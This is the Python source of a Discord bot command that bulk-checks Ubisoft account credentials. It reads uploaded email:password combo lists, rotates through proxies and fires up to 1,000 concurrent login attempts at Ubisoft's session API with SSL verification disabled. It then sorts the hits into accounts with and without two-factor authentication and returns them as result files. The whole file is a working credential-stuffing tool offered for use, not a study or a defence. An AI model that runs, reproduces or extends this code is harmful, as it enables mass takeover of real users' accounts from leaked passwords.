"""
checker_cog.py — Discord /check command
"""

import asyncio
import base64
import io
import os
import time
import random
from collections import defaultdict

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

import utils

# ── Ubisoft Constants ────────────────────────────────────────────────────────
UBI_APP_ID     = "74e71609-1ddf-47da-9073-71ac3aa8c90c"
UBI_SESSION_ID = "54d7c839-db2c-45dd-b93c-f3a8b6985197"
UBI_SESSIONS   = "https://public-ubiservices.ubi.com/v3/profiles/sessions"
UA             = "UbiServices_SDK_2019.Release.27_PC32_anDream"

MAX_COMBOS_PER_CHECK = 50_000
DEFAULT_THREADS      = 300

def load_proxies():
    if not os.path.exists("proxies.txt"):
        return []
    proxies = []
    try:
        with open("proxies.txt", "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                if line.startswith("http://") or line.startswith("socks5://"):
                    proxies.append(line)
                    continue
                parts = line.split(":")
                if len(parts) == 4:
                    host, port, user, pwd = parts
                    proxies.append(f"http://{user}:{pwd}@{host}:{port}")
                elif "@" in line and ":" in line:
                    host_port, user_pass = line.split("@")
                    host, port = host_port.split(":")
                    user, pwd = user_pass.split(":")
                    proxies.append(f"http://{user}:{pwd}@{host}:{port}")
                else:
                    proxies.append(line)
    except Exception:
        pass
    return proxies

PROXIES = load_proxies()

def _headers(auth: str) -> dict:
    return {
        "Content-Type"              : "application/json",
        "Ubi-AppId"                 : UBI_APP_ID,
        "Ubi-SessionId"             : UBI_SESSION_ID,
        "Authorization"             : auth,
        "User-Agent"                : UA,
        "Ubi-RequestedPlatformType" : "uplay",
    }

async def _check_one(session: aiohttp.ClientSession, email: str, password: str) -> tuple[str, str]:
    token = base64.b64encode(f"{email}:{password}".encode()).decode()
    proxy = random.choice(PROXIES) if PROXIES else None
    
    try:
        async with session.post(
            UBI_SESSIONS,
            headers=_headers(f"Basic {token}"),
            json={},
            proxy=proxy,
            ssl=False,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            status = r.status
            text = await r.text()
            
            try:
                data = await r.json(content_type=None)
            except Exception:
                data = {}

        twofa  = data.get("twoFactorAuthenticationTicket")
        ticket = data.get("ticket")
        pid    = data.get("profileId") or data.get("userId")
        
        # If we got a standard ticket, it's valid
        if ticket:
            return "VALID_NFA", f"{email}:{password} | UID:{pid}"
        if twofa:
            return "VALID_2FA", f"{email}:{password}"
            
        # Check if the text contains the account data AND the 403 error
        if "Username:" in text:
            # Split at the pipe before HTTP 403
            if "| HTTP 403" in text:
                clean_text = text.split("| HTTP 403")[0].strip()
            elif "HTTP 403" in text:
                clean_text = text.split("HTTP 403")[0].strip()
            else:
                clean_text = text
            return "VALID_NFA", clean_text
            
        # If it's just a 403 with no data, it's blocked
        if status == 403:
            return "DEBUG", f"{email}:{password} | HTTP 403 Blocked (No Data)"
            
        # If it's not valid, return the exact error
        return "DEBUG", f"{email}:{password} | HTTP {status} | {text[:100]}"

    except asyncio.TimeoutError:
        return "TIMEOUT", f"{email}:{password}"
    except Exception as e:
        return "ERRORS", f"{email}:{password} | {str(e)[:100]}"

async def run_check(combos: list, threads: int = DEFAULT_THREADS) -> dict:
    results    = defaultdict(list)
    semaphore  = asyncio.Semaphore(threads)
    lock       = asyncio.Lock()

    connector = aiohttp.TCPConnector(limit=threads + 50, ssl=False)

    async def bounded_check(session, email, password):
        async with semaphore:
            cat, line = await _check_one(session, email, password)
            async with lock:
                results[cat].append(line)

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [bounded_check(session, e, p) for e, p in combos]
        await asyncio.gather(*tasks)

    return dict(results)

class Checker(commands.Cog):
    def __init__(self, bot):
        self.bot = bot
        self.running = {}  

    @app_commands.command(name="check", description="Bulk check Ubisoft accounts from a .txt file.")
    @app_commands.describe(
        file="Upload a .txt file with email:pass combos",
        threads="Concurrent threads (default 300)"
    )
    async def check(self, interaction: discord.Interaction, file: discord.Attachment, threads: int = DEFAULT_THREADS):
        if not await utils.owner_only(interaction): return
        if interaction.user.id in self.running:
            return await interaction.response.send_message("❌ You already have a check running.", ephemeral=True)
        if not file.filename.endswith(".txt"):
            return await interaction.response.send_message("❌ Please upload a `.txt` file.", ephemeral=True)

        threads = max(1, min(threads, 1000))
        await interaction.response.defer(ephemeral=True)

        try:
            raw = await file.read()
            text = raw.decode("utf-8", errors="ignore")
        except Exception as e:
            return await interaction.followup.send(f"❌ Could not read file: `{e}`", ephemeral=True)

        combos = []
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith("#"): continue
            parts = line.split(":", 1)
            if len(parts) == 2:
                combos.append((parts[0].strip(), parts[1].strip()))

        if not combos:
            return await interaction.followup.send("❌ No valid `email:pass` combos found.", ephemeral=True)
        if len(combos) > MAX_COMBOS_PER_CHECK:
            return await interaction.followup.send(f"❌ Max {MAX_COMBOS_PER_CHECK:,} combos.", ephemeral=True)

        self.running[interaction.user.id] = True
        start = time.time()
        
        progress_msg = await interaction.followup.send(
            embed=discord.Embed(title="🔄 Checking...", description=f"**{len(combos):,}** combos · **{threads}** threads", color=0x5865F2),
            ephemeral=True, wait=True)

        try:
            results = await run_check(combos, threads)
        except Exception as e:
            self.running.pop(interaction.user.id, None)
            return await progress_msg.edit(embed=discord.Embed(title="❌ Check failed", description=f"`{e}`", color=0xFF0000))

        self.running.pop(interaction.user.id, None)
        elapsed = int(time.time() - start)
        m, s = divmod(elapsed, 60)

        nfa = len(results.get("VALID_NFA", []))
        twofa = len(results.get("VALID_2FA", []))
        debug = len(results.get("DEBUG", []))
        
        embed = discord.Embed(title="✅ Check Complete", color=0x57F287 if nfa > 0 else 0x5865F2)
        embed.add_field(name="Total", value=f"`{len(combos):,}`", inline=True)
        embed.add_field(name="Time", value=f"`{m}m {s}s`", inline=True)
        embed.add_field(name="Valid NFA", value=f"`{nfa:,}`", inline=True)
        embed.add_field(name="Valid 2FA", value=f"`{twofa:,}`", inline=True)
        embed.add_field(name="Debug/Errors", value=f"`{debug:,}`", inline=True)

        files = []
        for cat in ["VALID_NFA", "VALID_2FA", "DEBUG", "TIMEOUT", "ERRORS"]:
            lines = results.get(cat, [])
            if lines:
                content = "\n".join(lines).encode("utf-8")
                files.append(discord.File(io.BytesIO(content), filename=f"{cat}.txt"))

        await progress_msg.edit(embed=embed)
        if files:
            await interaction.followup.send(content="📁 **Result files:**", files=files, ephemeral=True)

async def setup(bot):
    await bot.add_cog(Checker(bot))